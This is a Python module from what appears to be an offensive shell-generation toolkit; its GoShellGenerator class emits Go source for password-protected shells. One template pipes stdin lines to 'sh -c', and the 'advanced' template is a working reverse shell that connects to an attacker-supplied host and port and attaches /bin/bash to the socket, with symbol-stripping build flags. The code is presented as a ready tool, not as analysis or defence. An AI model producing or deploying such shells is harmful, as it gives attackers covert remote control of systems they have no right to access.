"""Go Shell Generator - Compiled, statically-linked reverse/bind shells"""

import hashlib

from .base_generator import BaseShellGenerator


class GoShellGenerator(BaseShellGenerator):
    def __init__(self, password: str, obfuscation_level: int = 2):
        super().__init__(password, obfuscation_level)

    def get_language_name(self) -> str:
        return "Go"

    def get_file_extension(self) -> str:
        return ".go"

    def generate_basic_shell(self) -> str:
        pass_hash = hashlib.sha256(self.password.encode()).hexdigest()
        return f"""package main
import ("os";"os/exec";"crypto/sha256";"encoding/hex";"bufio";"fmt")
func main() {{
    if len(os.Args) < 2 {{os.Exit(1)}}
    h := sha256.Sum256([]byte(os.Args[1]))
    if hex.EncodeToString(h[:]) != "{pass_hash}" {{os.Exit(1)}}
    scanner := bufio.NewScanner(os.Stdin)
    for scanner.Scan() {{
        cmd := exec.Command("sh","-c",scanner.Text())
        out,_:=cmd.CombinedOutput()
        fmt.Println(string(out))
    }}
}}
// Compile: go build -ldflags="-s -w" shell.go
"""

    def generate_stealth_shell(self) -> str:
        return self.generate_basic_shell()

    def generate_advanced_shell(self) -> str:
        pass_hash = hashlib.sha256(self.password.encode()).hexdigest()
        return f"""package main
import("os";"net";"os/exec";"crypto/sha256";"encoding/hex")
func main(){{
    if len(os.Args)<4{{os.Exit(1)}}
    h:=sha256.Sum256([]byte(os.Args[1]))
    if hex.EncodeToString(h[:])!="{pass_hash}"{{os.Exit(1)}}
    c,_:=net.Dial("tcp",os.Args[2]+":"+os.Args[3])
    cmd:=exec.Command("/bin/bash")
    cmd.Stdin,cmd.Stdout,cmd.Stderr=c,c,c
    cmd.Run()
}}
// Compile: go build -ldflags="-s -w" shell.go
"""

    def generate_eval_shell(self) -> str:
        return self.generate_basic_shell()

    def generate_oneliner(self) -> str:
        return self.generate_basic_shell()
